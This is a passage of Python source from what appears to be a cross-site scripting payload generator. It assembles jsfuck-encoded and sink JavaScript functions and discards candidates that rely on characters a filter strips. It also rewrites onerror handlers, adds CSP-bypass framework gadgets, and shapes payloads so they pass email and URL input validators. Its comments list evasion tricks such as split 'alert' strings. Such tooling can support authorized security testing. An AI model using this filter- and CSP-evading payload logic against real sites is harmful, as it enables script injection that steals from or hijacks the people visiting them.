        raw_jfuncs = (
            ([] if deny else _rebuild_all(state.rsplit, scores, kw_dict, state.slash_ok))
            + [
                f
                for f in jsfuck_funcs(kw_dict, compact=True)
                if required_ok(f, scores)
            ]
            + fb_list
            + [f for f in _sink_fns(kw_dict) if required_ok(f, scores)]
        )
    elif state.rsplit and not deny and not any(
        f in funcs for f in raw_jfuncs
    ):
        raw_jfuncs = (
            _rebuild_all(state.rsplit, scores, kw_dict, state.slash_ok)
            + raw_jfuncs
        )

    # Drop fns whose bodies depend on join operators the filter strips —
    # e.g. `throw-0`, `"al"+"ert"`, `alert?.(1)`. A stripped operator
    # leaves an unparseable composite that static verification cannot
    # distinguish from a live one. (`;` and `%` are excluded: `;` inside
    # `&#...;` char refs still decodes via the no-semicolon grammar, and
    # the `%`-channel has its own `double_url_lt` gate.)
    _blocked_fn_chars = {
        ch
        for ch, key in (
            ("+", "plus"),
            ("-", "minus"),
            (",", "comma"),
            ("|", "pipe"),
            ("&", "amp"),
            ("^", "caret"),
            ("!", "bang"),
            ("=", "eq"),
            ("?", "quest"),
            (".", "dot"),
        )
        if not kw_dict.get(key, True)
    }
    if _blocked_fn_chars:
        raw_hfuncs = [
            f
            for f in raw_hfuncs
            if not any(c in f for c in _blocked_fn_chars)
        ]
        raw_jfuncs = [
            f
            for f in raw_jfuncs
            if not any(c in f for c in _blocked_fn_chars)
        ]

    def _qualify_handler_onerror(fn: str) -> str:
        if "onerror=" in fn and "self.onerror=" not in fn:
            return fn.replace("onerror=", "self.onerror=", 1)
        return fn

    # Escape `with(this)` shadowing inside inline event handlers (`on*=...`)
    state.hfuncs = [_qualify_handler_onerror(f) for f in raw_hfuncs]
    state.jfuncs = list(raw_jfuncs)

    if ctx.startswith("consuming:"):
        _compose_consuming(state)
    else:
        strategy = _CONTEXT_STRATEGIES.get(ctx)
        if strategy is not None:
            strategy(state)

    _compose_csp_framework_gadgets(state)

    # Strict-format gate: the input validator discards any value that fails
    # its grammar before reflection, so candidates must themselves carry
    # the surviving format shape — `"..."@x.y` for FILTER_VALIDATE_EMAIL,
    # `scheme://ref` for FILTER_VALIDATE_URL.
    if state.fmt_gate == "email":
        state.out = [c for c in state.out if c["payload"].endswith("@x.y")]
    elif state.fmt_gate == "url":
        state.out = [c for c in state.out if "://" in c["payload"]]

    return state.out
